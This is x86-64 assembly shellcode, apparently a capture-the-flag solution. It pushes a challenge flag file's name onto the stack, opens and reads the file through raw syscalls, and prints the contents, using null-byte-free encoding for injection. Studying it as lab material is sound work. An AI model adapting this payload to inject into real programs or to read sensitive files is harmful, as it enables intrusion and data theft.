.globl _start
_start:
    # push file name
	mov $0x00676e6f306f306f, %rax
	push %rax
	mov $0x306f306f306f306f, %rax
	push %rax
	mov $0x3030303030303030, %rax
	push %rax
	mov $0x303030306f6f6f6f, %rax
	push %rax
	mov $0x6f6f6f6f6f6f6f6f, %rax
	push %rax
	mov $0x6f6f6f6f6f6f6f6f, %rax
	push %rax
	mov $0x6f6f6f3030303030, %rax
	push %rax
	mov $0x3030303030303030, %rax
	push %rax
	mov $0x3030303030303030, %rax
	push %rax
	mov $0x303030306f6f6f6f, %rax
	push %rax
	mov $0x6f6f6f6f6f6f6f6f, %rax
	push %rax
	mov $0x6f6f6f6f6f6f6f6f, %rax
	push %rax
	mov $0x6f6f6f6f6f6f6f6f, %rax
	push %rax
	mov $0x6f6f6f6f6f6f6f6f, %rax
	push %rax
	mov $0x6f6f6f6f6f6f6f6f, %rax
	push %rax
	mov $0x6f6f6f6f6f6f6f6f, %rax
	push %rax
	mov $0x6f6f6f6f6f6f6f6f, %rax
	push %rax
	mov $0x6f6f6f6f6f6f6f6f, %rax
	push %rax
	mov $0x6f6f6f6f6f6f6f6f, %rax
	push %rax
	mov $0x6c5f797265765f73, %rax
	push %rax
	mov $0x695f656d616e5f65, %rax
	push %rax
	mov $0x6c69665f6568745f, %rax
	push %rax
	mov $0x7972726f732e656c, %rax
	push %rax
	mov $0x69665f736968745f, %rax
	push %rax
	mov $0x646165725f657361, %rax
	push %rax
	mov $0x656c705f656c6966, %rax
	push %rax
	mov $0x5f67616c665f726b, %rax
	push %rax
	mov $0x2e656c62616e7770, %rax
	push %rax
	mov $0x5f73695f73696874, %rax
	push %rax

    # -- open file --
    # 0x2 open:
    # - rdi = const char *filename
    # - rsi = int flags
    # - rdx = umode_t mode (optional)
    xor %rax, %rax  # clear syscall slot
    mov $0x2, %al   # open() syscall
    mov %rsp, %rdi  # *filename = stack pointer
    xor %rsi, %rsi  # clear flags slot; flags = 0 (readonly)
    syscall

    # -- filename cleanup --
    xor %rcx, %rcx  # clear intermediate register
    mov $232, %cl   # intermediate register to avoid null-bytes
	add %rcx, %rsp  # move stack pointer 232 bytes back

    # -- buffer allocation --
    mov $32, %cl    # intermediate register to avoid null-bytes
	sub %rcx, %rsp  # allocate 32 bytes on stack

    # -- read to buffer --
    # 0x0 read:
    # - rdi: unsigned int fd 
    # - rsi: char *buf
    # - rdx: size_t count
    mov %rax, %rdi  # fd = file descriptor from open()
    xor %rax, %rax  # clear syscall slot; read() syscall
    mov %rsp, %rsi  # *buf = stack pointer
    xor %rdx, %rdx  # clear count slot
    mov $32, %dl    # count = 32 bytes
    syscall

    # -- write buffer to stdout --
    # 0x1 write:
    # - rdi: unsigned int fd 
    # - rsi: const char *buf
    # - rdx: size_t count
    mov %rax, %rdx  # count = N bytes read from read()
    xor %rax, %rax  # clear syscall slot
    mov $1, %al     # write() syscall
    xor %rdi, %rdi  # clear fd slot
    mov $1, %dil    # fd = stdout
    mov %rsp, %rsi  # *buf = stack pointer
    syscall

    # exit
    xor %rax, %rax
    mov $0x3c, %al
    xor %rdi, %rdi
    syscall
